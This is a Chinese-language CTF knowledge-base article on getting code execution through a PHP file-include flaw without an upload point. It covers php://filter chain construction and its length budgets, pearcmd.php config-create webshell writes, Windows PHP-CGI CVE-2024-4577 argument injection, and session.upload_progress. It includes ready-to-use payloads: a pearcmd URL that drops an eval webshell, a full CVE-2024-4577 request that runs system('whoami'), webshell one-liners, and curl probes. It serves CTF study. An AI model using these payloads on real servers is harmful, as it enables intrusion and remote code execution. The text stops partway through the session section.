---
title: "CTF Web - PHP 无文件落地原语：filter chain / pearcmd / CGI / session"
categories: ["web"]
topics:
  - "php://filter chain 的逐字符构造原理与可用编码对"
  - "filter chain 长度预算：目标串字节数到 URL 长度的换算"
  - "pearcmd.php 的 argv 注入、加号切分与失败分支"
  - "Windows PHP-CGI CVE-2024-4577 的 best-fit 三重门"
  - "session.upload_progress 落盘、sess_ 前缀与 GC 窗口"
  - "php://input、日志投毒与临时文件竞争的兜底选型"
signals:
  - "存在 include/require 且参数可控，但没有任何上传点与写文件能力"
  - "phpinfo 里 allow_url_include=Off 而 include 点仍然存在"
  - "报错暴露 Failed opening '/usr/local/lib/php/pearcmd.php' 之类 pear 路径"
  - "响应头 Server 为 Apache/2.4.x (Win64) 且 PHP 版本在 8.3.7 及以下"
  - "phpinfo 中 register_argc_argv 为 On，或 session.upload_progress.enabled 为 On"
  - "include 参数被自动追加 .php 后缀，或前面拼了固定目录前缀"
  - "上传接口没有回显，但 Set-Cookie 带 PHPSESSID 且响应明显变慢"
  - "WAF 拦截 php://filter、convert. 或 base64 等关键字"
load_when: "目标是 PHP 的 include 点、又没有可写的落地路径时加载：要在 filter chain、pearcmd、Windows CGI 与 session.upload_progress 之间做选型与长度/时序预算，或需要判断某条原语为什么失败、报错落在哪一层时"
---
# CTF Web - PHP 无文件落地原语：filter chain / pearcmd / CGI / session

> **适用版本**：PHP 5.4 – 8.5（filter chain、pearcmd、session.upload_progress 全区间可用）；Windows PHP-CGI 8.3.7 / 8.2.19 / 8.1.28 及以下受 CVE-2024-4577 影响。
> **最后更新**：2026-12-14
> **覆盖**：php://filter chain 的逐字符构造与长度预算、pearcmd.php 的 argv 注入、CVE-2024-4577 的 best-fit 触发条件、session.upload_progress 的落盘与 GC 时序，以及 php://input / 日志投毒 / 临时文件竞争的兜底选型。
> **参考**：synacktiv 的 php_filter_chain_generator 源码、PHP 官方手册的 filter 与 session.upload-progress 章节、NVD 的 CVE-2024-4577 条目，完整清单见文末。
> **边界**：只讨论"不落地文件"这一层原语。filter 链的通用语法与 LFI 基础见 [web-lfi-filter-chain.md](knowledge/web-lfi-filter-chain.md)，CGI 漏洞的环境与复现细节见 [web-php-cgi-cve-2024-4577.md](knowledge/web-php-cgi-cve-2024-4577.md)，session 机制全貌见 [web-php-session-upload-progress.md](knowledge/web-php-session-upload-progress.md)，PHP 语言层杂项见 [web-php-tricks.md](knowledge/web-php-tricks.md)。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

"无文件落地"这个说法容易误导：本节四个原语里，pearcmd 和 session.upload_progress **都要落文件**，只是落点不在你手上——一个由 pear 自己写，一个由 PHP 的 session 模块自己写。真正的分界线是：**你有没有一次可控的写操作**。filter chain 不需要写；CGI 不需要写；pearcmd 需要满足 `register_argc_argv=On` 且 pear 目录可 include；session 需要 `upload_progress.enabled=On` 且 `save_path` 在 include 可达范围内。

所以 triage 的第一个动作不是"试 payload"，而是把入口形态确定下来。按顺序问四个问题：

1. **include 点的参数形态**。是原样 `include $_GET['file']`，还是 `include 'pages/' . $_GET['p'] . '.php'`，还是 `include $_GET['p'] . '.html'`？前缀拼接直接判死 `php://` 系（因为 `pages/php://filter/...` 不是合法 wrapper），后缀拼接可以靠 `php://temp/任意后缀` 或 `?` 截断（PHP 8 之后 `%00` 截断已废，`?` 对 wrapper 无效，只剩 `php://temp/x.php` 这种资源名伪装）。
2. **操作系统与 SAPI**。`Server` 头里有 `Win64`、`Win32` 说明是 Windows，PHP 若是 CGI/FastCGI 形态就要立刻测 CVE-2024-4577；Linux 下看 `X-Powered-By`、报错页里的路径分隔符（`\` 还是 `/`）、`DOCUMENT_ROOT` 风格。
3. **能不能读到配置**。有 phpinfo 最好，一次性拿到 `allow_url_include`、`allow_url_fopen`、`register_argc_argv`、`session.save_path`、`session.upload_progress.*`、`open_basedir`、`disable_functions`、`Loaded Configuration File`。没有 phpinfo 就靠报错和 LFI 回读：`/etc/php/*/php.ini` 通常读不全（含大量注释）但 `php.ini` 里 `allow_url_include` 一行足够；Debian 系还可以读 `/etc/php/8.2/apache2/conf.d/*.ini`。
4. **有没有随手可用的上传接口**。文件上传 + 临时文件竞争是最笨但最稳的一条，前提是 `upload_tmp_dir` 可读且文件名可预测；有上传但拿不到回显时，结合 `session.upload_progress` 的 `files[0].tmp_name` 可以**直接读出临时文件名**，把盲猜变成定向 include，这是很多人漏掉的一步。

下面的表把常见现象直接映射到第一优先原语，避免把时间浪费在不可能的路径上：

| 现场特征 | 第一优先 | 前置条件 | 典型失败特征 |
| --- | --- | --- | --- |
| `include ($_GET['file'])` 原样拼接，Linux | filter chain | 有 iconv 扩展、URL 长度够 | 页面空白，`convert.iconv` 报 `Unknown filter` |
| 同上，但参数被 `preg_match('/php|filter/i')` 拦 | 换编码对或改走 pearcmd | 过滤器名不能改名，只能换原语 | WAF 直接 403 或参数被清空 |
| PHP 官方 Docker 镜像 / Debian 装 php-pear | pearcmd | `register_argc_argv=On` | 只输出 pear 的 Usage 文本 |
| Windows + Apache + PHP 8.3.7 及以下 | CVE-2024-4577 | 代码页 936/950/932 | 页面正常渲染，body 未执行 |
| 有 PHPSESSID、有 multipart 上传 | session.upload_progress | `upload_progress.enabled=On` | `sess_` 文件不存在或内容为空 |
| 只能读、不能 include（无 LFI 执行面） | 读源码/配置，找二级入口 | 无 | 读完还是读，没有代码执行 |

几个高性价比的探测请求，成本极低但信息量很大：

```bash
# 1) 判断 include 是否真的执行：链一个只读探针，能出 phpinfo 就说明 iconv 与 wrapper 都活着
curl -s "http://t/index.php?file=php://filter/convert.base64-encode/resource=/etc/passwd" | head

# 2) 判断是否有后缀拼接：故意给一个不存在的名字，看报错里的完整路径
curl -s "http://t/index.php?file=NOPE" | grep -o "Failed opening[^<]*"

# 3) 判断 pear 是否在位：直接 include，出现 pear 用法说明说明文件存在
curl -s "http://t/index.php?file=/usr/local/lib/php/pearcmd.php" | head -40

# 4) 判断 session 落点：先打一个最小 multipart，再去 LFI 读 sess_ 文件
curl -s -b "PHPSESSID=ctf" -F "PHP_SESSION_UPLOAD_PROGRESS=ctf" -F "f=@/etc/hostname" "http://t/index.php?file=NOPE"
```

第 3 条值得强调：`pearcmd.php` 被 include 后会**自己打印用法**（`Usage: pear [options] command [command-options] <parameters>` 一类文本）。这不是报错，是它作为 CLI 脚本被塞进 web SAPI 后的正常表现，看到它就等于确认了"路径对 + 可 include + argv 机制将被触发"，是比读文件更强的信号。反过来，如果返回 `include(): Failed to open stream`，说明路径不对，换下一个候选；如果返回空白，可能被 `open_basedir` 挡在门外（此时报错通常也一起被关掉了）。

第 4 条的读法是：`sess_` 文件的存在性与 `save_path` 强相关。发行版打包的 PHP 通常把 `session.save_path` 设成 `/var/lib/php/sessions`（Debian/Ubuntu 的 `php-common` 会建这个目录并设 1733 权限，只有 www-data 能写），官方 Docker 镜像没有 ini 覆盖时退回 `/tmp`。WAF 或 `open_basedir` 往往把 `/tmp` 放行而把 `/var/lib/php` 拦掉，反过来也常见，所以两个路径都要试。

## 核心知识点

### filter chain 的无文件前提与 wrapper 形态

LFI 解题真正的卡点从来不是"读文件"，而是"让被 include 的字节是可执行的 PHP"。写文件原语（上传、日志投毒、session 落盘）都要求一次写权限或者一次时序窗口；filter chain 把"写"这一步彻底删掉，改成"读的时候顺路做变换"。

机制在 stream wrapper 这一层。`include` 的参数经过 `php_stream_open_wrapper` 解析，`php://filter` 是内置 wrapper，语法：

```
php://filter/[read=<过滤器链>]/resource=<被包装的流>
```

`read=` 可以省略，省略时整串都当过滤器链；过滤器用 `|` 从左到右串联，每个过滤器的输出喂给下一个；`/resource=` 后面可以是任何 stream，包括 `php://memory`、`php://temp`、`data://`、以及普通文件路径。`include` 拿到的是**整条链输出后的字节**，然后照常做 PHP 词法/语法分析——这就是"无文件"的全部秘密。

链的载体 `/resource=php://temp` 是一个空流：`php://temp` 在第一次读写时才在临时目录里创建匿名文件，初识长度为 0；`php://memory` 更直接，纯内存。空流本身没有内容，但 **iconv 过滤器对空输入不是恒等变换**：

```text
convert.iconv.UTF8.CSISO2022KR 对空输入 → "\x1b$)C"（4 字节，ISO-2022-KR 的转义序列）
```

这条性质是整个攻击的地基。每次把这条过滤器塞进链里，输出就会**在流的最前面**多出 `\x1b$)C`，而流里已经存在的内容被整体往后推。攻击者不需要提供任何输入字节，只需要重复"塞过滤器"这个动作，就能让流内容无限增长——增长的部分全是这 4 个字节的变体。

第二块地基是 `convert.base64-decode` 的宽容度。它的实现会**丢弃所有不在 base64 字母表里的字节**（`A-Z a-z 0-9 + / =`），而不是报错退出。所以 `\x1b$)C` 进 decode 之后，`\x1b`、`$`、`)` 被丢掉，只剩下一个 `C`。这就把"4 字节噪声"压成了"1 个合法 base64 字符"，正是构造目标 base64 串所需要的粒度。

第三块是归一化。链里每轮构造完，都要用 `convert.base64-decode|convert.base64-encode` 把流重新压成合法 base64 文本（`+` `/` `=` 三种符号允许出现），再用 `convert.iconv.UTF8.UTF7` 把 `=` 去掉——因为 padding 会让后续 decode 提前截断，而 UTF-7 的转换会丢弃 `=`。这一步是"复位"，把中间态洗回干净的 base64 字符集，供下一轮继续。

关于 `php://` 与 `allow_url_include` 的关系要记准：`allow_url_include` 管的是 `http(s)://`、`ftp://`、`data://` 这类**会引入外部数据**的 wrapper；`php://`、`file://`、`glob://` 不在它的管辖范围内。所以在 `allow_url_include=Off` 的默认配置下，`php://filter` 依然可用，而 `data://text/plain;base64,...` 会被拒（报错形如 `include(): data:// wrapper is disabled in the server configuration by allow_url_include=0`）。这条差异直接决定了"没有上传点时先试 filter chain、别试 data://"。

最后是 `open_basedir`。`php://filter` 本身不落地文件，内层 `resource=php://temp` 也没有路径，因此不受 `open_basedir` 对本地路径的限制；只有当 `resource=` 指向真实文件时，`open_basedir` 才会在打开资源那一步生效。实践中真正会挡住链的是 `iconv` 扩展被裁掉（musl/Alpine 的精简镜像、`--disable-iconv` 的编译参数），以及 WAF 对 `convert.`、`php://` 的字符串匹配。

### 逐字符构造算法：从空流到 PHP 源码

生成器的输入是"想要的 PHP 代码"，输出是一条 URL 安全的过滤器链。整个算法是**按目标 base64 串逆序逐字符注入**，因为每轮新增的字节都 prepend 到流首，先注入的最终会落在后面。

设目标代码 `P`，`B = base64(P)`（标准字母表，含 `+/=`）。链的结构固定为三段：

```
头：php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|
中：for c in reversed(B): conversions[c] + "|"
尾：convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp
```

`conversions[c]` 是一个 64 项的表，每项是 1–4 个 `convert.iconv.*` 过滤器，作用是把当轮 prepend 的 4 字节洗成"整条流里恰好出现 1 个合法 base64 字符 `c`"，同时不破坏流里已经累积的 base64 文本。执行时按下面的循环走：

1. **头段**：先 prepend 种子。`CSISO2022KR` 输出 `\x1b$)C`，然后 `base64-encode` 把 4 字节编码成 `GyQpQw==` 一类文本，`UTF8.UTF7` 去掉 `=`。此时流里有一段干净 base64。
2. **单字符轮**：`conversions[c]` 把这轮的 4 字节洗成恰好一个 `c`（其余字节落进 base64 字母表的补集），`base64-decode` 丢弃非法字节、只留一个 `c` 与原有文本一起解码……注意这里 decode 的宽容是**逐字节的**：非法字节被跳过，合法字符被收集，凑够 4 个就解出 3 字节，不足 4 个留作残片。
3. **复位**：`base64-encode` 把上一步的残片重新编码，`UTF8.UTF7` 去掉 padding，使流重新变成"干净的 base64 文本"，长度恰好增长 1 个字符。
4. **迭代**：对 `reversed(B)` 的每个字符执行 2–3，最终流的内容就是 `B` 本身（可能带少量可被容忍的残片）。
5. **收尾**：`convert.base64-decode` 一次性把 `B` 解码成 `P` 的原始字节，PHP 开始解析 `<?php ... ?>` 或 `<?=...?>`。

几个实现细节决定成败：

- **必须逆序**。`prepend` 语义使得最后注入的字符位于流首；要让 `B[::-1]` 逐个落在正确位置，迭代顺序就得是 `reversed(B)`。搞反了会得到反转的 base64，解码出来是乱码。
- **`=` 必须消掉**。目标 base64 的尾部 padding 如果留在流里，`base64-decode` 会在那里终止，后面的字节全被丢弃。消掉的方式是在每轮复位时用 `convert.iconv.UTF8.UTF7`——UTF-7 编码不允许 `=` 作为普通字符，转换时直接丢弃。
- **`+` 和 `/` 也要处理**。它们是合法 base64 字符但出现在 URL 里语义特殊（`+` 会被表单解码成空格）。生成器对这两个字符有专门的 `conversions` 项（长度分别为 95 和 109 字节），构造出来的流里它们只存在于过滤器名中，不会作为 URL 参数值出现——但如果你手动拼接 URL，务必对整串做一次 `urlencode` 之外的处理，别让客户端把 `+` 变成空格。
- **payload 不能含 `?`**。`<?` 会被 URL 解析成 query 分隔符（如果你把整条链塞在 query 里）。生成器只对 payload 做 base64，所以原始 `?` 不会出现在 URL 中；但如果 payload 里要写 `<?php`，进 base64 就好了，无需担心。
- **`php://temp` 后缀**：`resource=php://temp/x.php` 依然被解析成 temp 流，资源名部分被忽略。当目标代码是 `include $_GET['f'] . '.php'` 时，链尾写成 `/resource=php://temp/x.php` 就能让拼接出来的路径整体变成"一个合法的 temp 流名"，从而绕过后缀追加。

一个可直接核对的中间态验证方法：把链截断到"头 + 前 5 个字符组 + 尾"，用 `php -r` 本地跑一遍，把 wrapper 换成 `php://temp` 直接读，观察输出是否是目标 base64 的前 5 个字符。生成器自带的 `--rawbase64` 参数就是干这个的（保留最后的 decode，只输出中间 base64），报错时它是最快的定位手段。

### 可用编码对与被过滤字符的替代链

64 项表不是手写的，是穷举出来的。判定标准：对任意输入 `s`（尤其是 `\x1b$)C` 这类种子），存在一组 `convert.iconv.*` 使得 `preg_replace('/[^a-zA-Z0-9=+\/]/', '', iconv_chain(s))` 的长度恰好为 1，且那个字符就是想要的 `c`。穷举空间是"字符集对 × 顺序"，实际只用到几十个字符集对，因为大多数对是 ASCII 透明的（不破坏已累积的 base64 文本）。

用到的编码族大致分五类，理解分类比背表有用：

| 族 | 代表字符集 | 在链里的作用 |
| --- | --- | --- |
| ISO-2022 系 | `CSISO2022KR`、`ISO2022CNEXT`、`ISO-2022-JP-3`、`CSISO90` | 带转义序列的状态机编码，prepend 种子与制造"半个字符"残片 |
| UCS/UTF 变长 | `UCS-2`、`UCS-4`、`UTF-16LE/BE`、`UTF-32BE/LE`、`UNICODE` | 改变字节宽度，把 4 字节种子拆成 1–2 字节的碎片 |
| 单字节高位 | `ISO-8859-x`、`CP8xx`、`CP12xx`、`KOI8-U`、`MAC*` | 一对一映射，用来把碎片"染色"成非 base64 字节 |
| 东亚多字节 | `CP936`、`CP950`、`BIG5`、`GB13000`、`SHIFT_JISX0213`、`EUC-JP-MS`、`UHC`、`JOHAB` | 双字节映射，把 2 个字符合成 1 个，制造长度塌缩 |
| EBCDIC 系 | `CP037`、`CP500`、`IBM943`、`IBM932`、`CP1046`、`CP1161` | 非 ASCII 排序的码表，打乱字节分布后更容易撞出唯一幸存字符 |

链里每个 `conversions[c]` 的过滤器个数分布不均：`=` 是 0 个（直接丢弃），`C` 只要 1 个（`convert.iconv.UTF8.CSISO2022KR` 单独就能让 `C` 幸存），22 个字符要 2 个，13 个字符要 3 个，28 个字符要 4 个。这就是长度预算里"不同 base64 字符价格不同"的根源。

WAF 场景下真正的问题是"哪些字符可以换皮"。结论不乐观，但边界要清楚：

| 被过滤对象 | 是否可替代 | 替代方式与后果 |
| --- | --- | --- |
| `php://filter` 整串 | 不可替代 | wrapper 名固定；只能大小写混写或 `%3A%2F%2F` 编码，PHP 在解析 wrapper 前会做一次 URL 解码 |
| `convert.` | 不可替代 | 所有 iconv/base64 过滤器都在这个前缀下，换名无解 |
| `.`（点号） | 不可替代 | 过滤器名靠点分段，`convert\iconv` 不合法 |
| `|`（管道符） | 不可替代 | 过滤器串联唯一分隔符；`%7C` 在 query 里能过 WAF，但要确认 PHP 侧解码 |
| `resource=` 的 `=` | 可替代 | `%3D`、`%253D`（二次编码）视 WAF 层数而定 |
| `base64` 关键字 | 部分可替代 | 4 个 base64 过滤器是硬依赖；去掉尾部的 `base64-decode` 会让链只输出中间态，无法 RCE |
| payload 里的 `<?` / `system` / `eval` | 可替代 | 链本身不含 payload 明文，天然绕过；payload 只活在 base64 里 |
| `+` `/` `=` | 无需替代 | 它们只出现在链内部，不进入 URL 的可见部分 |

由此得到一条实用判据：**WAF 只要拦 `.`、`|`、`convert`、`php` 中的任意一类，filter chain 就基本判死**，此时应该转 pearcmd（不需要过滤器语法，只需要一次 include）或 session 落盘。反过来，WAF 只拦 `<?`、`eval`、`system`、`base64_decode` 这类 payload 关键字时，filter chain 几乎不受影响——这正是它在实战里比"日志投毒"更受欢迎的原因：URL 里一个危险字符都没有。

还有一类"替代"发生在编码层：当目标字符集裁剪了某个 `convert.iconv` 目标（典型是 Alpine 的 musl 或 `--with-iconv` 关掉某些码表），生成器给出的链会报 `Unknown filter` 或 `iconv` 转换失败。定位方法是二分：把链砍成两段分别请求，看哪段开始报错；常见缺表是 `CP9xx` 与 `EBCDIC` 系。降级方案是用"只用 `UTF8.CSISO2022KR` + 少量 ISO-8859 对"的手写短链，代价是构造不出全部 64 个字符。

### 长度预算：目标串长度到链长度

链的长度是可计算的，这一点在 CTF 里极其关键：请求行超过 `LimitRequestLine` 会被 414 直接拒掉，而你去掉两三个字符组就可能刚好卡进预算。

结构上，链 = 固定段 + 每个 base64 字符的字符组。固定段实测 199 字节（头 90 + 尾 109，含 wrapper 与 `/resource=php://temp`）：

```text
头  php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|   = 90
尾  convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp  = 109
```

每个字符组的长度 `g(c) = len(conversions[c]) + 1`（`+1` 是串联用的 `|`），64 项合计 5494 字节，均值 85.84。所以：

```text
L(N) = 199 + Σ_{c ∈ base64(P)} g(c)
     ≈ 199 + 85.84 × (4/3) × N
     = 199 + 114.5 × N        （N 为 payload 字节数，误差 ±5%）
```

实测（按生成器的表逐字符累加，含 wrapper 与 `/resource=`）：

| payload | 字节 | base64 长度 | 链长度 | 每字节当量 |
| --- | --- | --- | --- | --- |
| `<?=`id`;?>` | 10 | 16 | 1383 | 138.3 |
| `<?=eval($_POST[1]);?>` | 21 | 28 | 2547 | 121.3 |
| `<?=system($_GET[1]);?>` | 22 | 32 | 2590 | 117.7 |
| `<?=` + 填充（40B） | 40 | 56 | 4945 | 123.6 |
| 填充到 100B | 100 | 136 | 12065 | 120.7 |
| 填充到 200B | 200 | 268 | 23853 | 119.3 |
| 填充到 1000B | 1000 | 1336 | 118865 | 118.9 |

两个反直觉的点：

- **当量不是常数**。小 payload 因为固定段占比高，当量被抬高（138.3）；大 payload 里 `C`（31 字节）这类便宜字符占比变化，当量在 113–124 之间浮动。做预算时按 114.5 算期望值，按 124 算最坏值。
- **均值公式会低估**。原因是最坏分布：如果 base64 串里 `F`、`T`、`l`（114–118 字节）密集，链会比均值长 4%–6%；反之 `C`、`k`、`u`、`w`（31–49 字节）密集会短 3%。所以别拿公式当硬约束，拿"脚本 + 实测"。

请求行预算换算（以响应头和请求路径合计 60 字节开销估）：

| 服务器限制 | 默认值 | 可用链长 | 可容纳 payload |
| --- | --- | --- | --- |
| Apache `LimitRequestLine` | 8190 | ≈8130 | ≤69 字节 |
| nginx `large_client_header_buffers` | 4×8k | ≈7940 | ≤67 字节 |
| 前述任一被调到 4k | 4096 | ≈4036 | ≤33 字节 |
| IIS `maxQueryString` / 代理 2k | 2048 | ≈1988 | ≤15 字节 |
| 1k 级反向代理 | 1024 | ≈964 | ≤6 字节（几乎不可用） |

由这张表能推出实战策略：**GET 传链时 payload 必须压到 70 字节以内**，而 `<?=eval($_POST[1]);?>`（21 字节）足够了——把真正的逻辑放进 POST body，链里只放一行"转发器"。如果目标把参数放在 POST body（不受请求行限制），链可以长得多，此时才考虑塞入完整的一句话或者 `system($_POST[1])` 直调。

压缩 payload 的模板，按体积排序：

```php
<?=`$_GET[0]`;?>              // 15B，反引号执行，最短
<?=eval($_POST[1]);?>         // 21B，通用
<?=system($_GET[1]);?>        // 22B，有回显
<?php include$_GET[0];?>      // 24B，二次包含（用于链镶链）
```

如果目标对 include 追加了前缀（`include 'pages/'.$f`），filter chain 直接出局——`pages/php://filter/...` 不是 wrapper。后缀追加则用 `/resource=php://temp/.php` 抵消。若前缀是变量拼接而非字面量，观察报错里的完整路径长度，有时候能靠目录穿越 `../` 把前缀抵消掉再重新进入 wrapper。

### pearcmd.php：argv 注入、加号切分与三个失败条件

`pearcmd.php` 是 PEAR 的命令行入口脚本，随 `php-pear` 包安装，默认在 `/usr/local/lib/php/` 或 `/usr/share/php/`。它被 include 后会像 CLI 程序一样解析 `$_SERVER['argv']` 并执行子命令，其中 `config-create` 会**把参数内容写进指定文件**——这就把"无写权限"变成了"pear 替你写"。

触发前提只有一条：`register_argc_argv = On`。PHP 在请求初始化阶段（早于脚本执行）会调用 `php_build_argv()`：把 `QUERY_STRING` 按**字面 `+`** 切成若干段，逐段做 `php_url_decode`，结果写进 `$_SERVER['argv']` 并拼成 `$_SERVER['argc']`。注意三件事：

- 切分发生在解码**之前**，所以 `+` 是分隔符，`%2B` 解码后才是参数内部的加号，`%20` 是空格；
- `=` 不参与切分，`config-create` 的参数可以带 `=`；
- 这套逻辑只在 `register_argc_argv=On` 时执行，`php.ini-production` 里默认是 `Off`，但**官方 Docker 镜像不带 ini**，编译默认值为 `On`，所以 `php:8.2-apache` 一类镜像天然满足。

一个完整可用的 URL（`file` 参数是 include 点）：

```text
http://t/index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=eval($_POST[1]);?>+/tmp/x.php
```

拆开看 argv：

```text
argv[0] = ""                                          （脚本名位置，被首个 + 置空）
argv[1] = "config-create"
argv[2] = "/&file=/usr/local/lib/php/pearcmd.php&/<?=eval($_POST[1]);?>"
argv[3] = "/tmp/x.php"
```

`argv[2]` 是 `config-create` 的 `root` 参数，它同时"夹带"了 include 参数 `file=...`（因为 `&file=` 在同一个 query 段里）与 payload。pear 会生成一份配置文件写到 `/tmp/x.php`，内容里带上 `root` 的值，于是文件里出现 `<?=eval($_POST[1]);?>`。随后再发一次 `?file=/tmp/x.php` 就能执行。

这依赖于两个默认行为，缺一个就失败：`pear` 用 `root` 参数拼配置模板时**不做转义**（模板是纯文本），以及 `<?=` 从 PHP 5.4 起恒开、不依赖 `short_open_tag`。如果你改用 `<?php ... ?>`，多出的 5 个字节在 URL 里不算问题，但在某些 pear 版本的模板里会被 `\n` 截断成多行，写出来的文件仍然可执行。

路径候选要按镜像类型记，猜错就是一条 `Failed to open stream`：

| 环境 | 路径 |
| --- | --- |
| 官方 Docker `php:*`（/usr/local 前缀） | `/usr/local/lib/php/pearcmd.php` |
| Debian/Ubuntu `php-pear` 包 | `/usr/share/php/pearcmd.php` |
| CentOS/RHEL 的 `php-pear` | `/usr/share/pear/pearcmd.php` |
| Windows XAMPP / 官方 zip | `C:\php\pear\pearcmd.php`（URL 里用 `/`） |
| 自定义 prefix 编译 | `<prefix>/lib/php/pearcmd.php` |

失败时按报错特征反查，三个条件对应三类错误：

1. **`register_argc_argv=Off`**。表现是 include 成功但页面只输出 pear 的用法说明（`Usage: pear [options] command ...`），`/tmp/x.php` 不存在。PHP 8 起还会伴随 `Warning: Undefined array key "argv"` / `"argc"`——这条 warning 是"文件在位但 argv 机制没开"的铁证，与路径错不同。
2. **`pearcmd.php` 不在预期路径**。报 `include(): Failed opening '/usr/share/php/pearcmd.php' for inclusion` 或 `Warning: include(/usr/share/php/pearcmd.php): Failed to open stream: No such file or directory`，绝对路径原样回显，等于免费拿到目录探测结果。
3. **`open_basedir` / 目录权限挡路**。pear 能跑但写目标失败，报 `file_put_contents(): Failed to open stream: Operation not permitted`、`open_basedir restriction in effect` 或 `pear: cannot write ...`；此时换 `/dev/shm`、`/var/tmp`、web 根下的可写目录（`uploads/`、`cache/`）再试。
4. **远端 pear（`allow_url_include` 场景）**。如果 pear 路径不可读、你试图 include 远端的 `pearcmd.php`，会因为 `allow_url_include=Off` 直接死在 `include(): http:// wrapper is disabled ... by allow_url_include=0`。这条与前面三条区分度很高，看到就知道方向错了。

pear 的其他子命令在 CTF 里也有用：`+list+` 用于探测 pear 是否可用（输出已安装包列表），`+install+--installroot+...` 与 `+download+http://+/--to+`（需 `allow_url_fopen=On`）可以在无法 `config-create` 时落文件。`+run-tests+` 在旧版本里能执行 PHP 文件，如今多数被移除，别当主路线。

与 filter chain 的分工要清楚：pearcmd 需要两次 include（先写再执行），但每次都很短；filter chain 只需一次 include，但 URL 可能超长。**先看 URL 预算，再决定用哪个**——这是实际决策顺序。

### CVE-2024-4577：Windows CGI 的 best-fit 三重门

漏洞本体在 Windows 上 `php-cgi` 的 argv 交接：Web 服务器把 URL 的查询串交给 php-cgi 作为命令行参数，而 PHP 依赖系统 ANSI 代码页把 `-d`、`-c` 这类开关识别出来。当系统代码页是 **936（简体中文）/ 950（繁体中文）/ 932（日文）** 时，Windows 的 `WideCharToMultiByte` 启用了 best-fit 映射，U+00AD（SOFT HYPHEN，URL 里是 `%AD`）会被"最佳匹配"成 ASCII 的 `-`（0x2D）。于是 `%ADd` 在 php-cgi 眼里就是 `-d`。

三重门必须**同时**成立，这是判断题目的关键：

1. **Windows + CGI/FastCGI 的 php-cgi**。`mod_php`（Apache 模块）不走命令行，免疫；Linux 上的 php-fpm 也免疫。典型形态：XAMPP（`Server: Apache/2.4.x (Win64)`）、Windows 上配 `ScriptAlias /php-cgi` 的 Apache、IIS 的 CGI 映射。
2. **系统 ANSI 代码页 936/950/932**。英文 Windows（437/1252）不触发，因为 best-fit 表里 U+00AD 映射不到 `-`。判断方法：看响应里的中文乱码/日期格式，或者试 `%ADd` 前后行为差异。
3. **请求真的进了 php-cgi 的参数解析**。`cgi.force_redirect` 只约束"是否由 web server 拉起"这一件事，由 Apache/IIS 拉起的 php-cgi 天然满足；真正的变量是 web 服务器有没有改写或丢弃 query、以及 handler 是否按 CGI 形态透传。

最小可用请求：

```http
POST /index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

<?php system('whoami');?>
```

拆解：两个注入参数是 `-d allow_url_include=1` 与 `-d auto_prepend_file=php://input`。前者让 `php://input` 可被 include（这一步在 8.x 默认配置下必需，因为 `allow_url_include` 默认 `Off`），后者让每个被执行的脚本在开头 prepend 请求体。请求体里的 PHP 代码必须是**合法 PHP**（含 `<?php`），否则 prepend 的只是纯文本。

不需要 `allow_url_include` 的变体：把 `auto_prepend_file` 指到一个已存在的本地文件，或者指到 `php://filter` 链（链本身不吃 `allow_url_include`）：

```text
?%ADd+auto_prepend_file%3dphp://filter/convert.base64-encode/resource=index.php
```

失败特征分三类，区分度很高：

- **页面正常返回但 body 没执行**：注入的成功率问题——代码页不对，或者参数被 `%AD` 过滤掉了。把 `%AD` 换成 `%AD%AD`、`%C2%AD`（UTF-8 编码的 U+00AD 两字节）试。
- **500 / 页面空白 / 报 `PHP Warning: Unknown: Failed to open stream`**：`auto_prepend_file` 指向的流打不开，多半是 `php://input` 被 `enable_post_data_reading=Off` 吃掉，或者 body 不是合法 PHP。
- **403 或 Apache 直接拒绝**：`mod_rewrite`/WAF 规则拦了含 `%AD` 的请求；看 access log 里是否留痕，有时是 `LimitRequestLine` 超限（这种是 414）。

与前面两个"同族 CVE"的差异值得背下来：

| CVE | 触发面 | 修复版本 | 现状 |
| --- | --- | --- | --- |
| CVE-2012-1823 | 任意平台的 CGI，查询串整段进 argv | 5.4.2 / 5.3.12 | 仅历史题，现代环境不复现 |
| CVE-2019-11043 | nginx + php-fpm，`PATH_INFO` 越界写 `php.ini` 项 | 7.1.33 / 7.2.24 / 7.3.11 | 需特定 nginx 配置，少见 |
| CVE-2024-4577 | Windows php-cgi + 中日韩代码页 best-fit | 8.3.8 / 8.2.20 / 8.1.29 | 2024-06 后逐步退场，老镜像仍中 |

修复方式是升级；缓解手段（改 locale 到 UTF-8、禁用 CGI）在 CTF 里不必讨论。要判断目标是否在窗口内，最省事的办法是看 `phpinfo` 的 PHP 版本与 `Server` 头，再看 `AllowOverride` 后面有没有 `XAMPP` 的默认页——XAMPP 是这类题目最常见的载体。

### session.upload_progress：sess_ 落盘与 GC 窗口

`session.upload_progress` 是 PHP 为"上传进度条"设计的特性：当 multipart 请求里含一个名字等于 `session.upload_progress.name`（默认 `PHP_SESSION_UPLOAD_PROGRESS`）的 POST 字段时，PHP 会把上传进度写进**会话文件**，进度信息在任何脚本执行**之前**写入，而且**用户自定义的 save handler 永不生效**（手册原文）。这意味着：即使目标应用从不调用 `session_start()`、即使它注册了 Redis/Memcached 的 handler，session 模块自己仍会把数据写进 `session.save_path` 下的 `sess_<sid>` 文件。

四个名字要分清：

| 概念 | 默认值 | 说明 |
| --- | --- | --- |
| `session.upload_progress.enabled` | `On` | 总开关 |
| `session.upload_progress.prefix` | `upload_progress_` | 进度键前缀 |
| `session.upload_progress.name` | `PHP_SESSION_UPLOAD_PROGRESS` | 触发字段的**字段名** |
| `session.save_path` | `/var/lib/php/sessions` 或 `/tmp` | 落盘目录 |
| `session.upload_progress.cleanup` | `On` | POST 读完即清除进度数据 |
| `session.gc_maxlifetime` | `1440` | 过期时间（秒） |

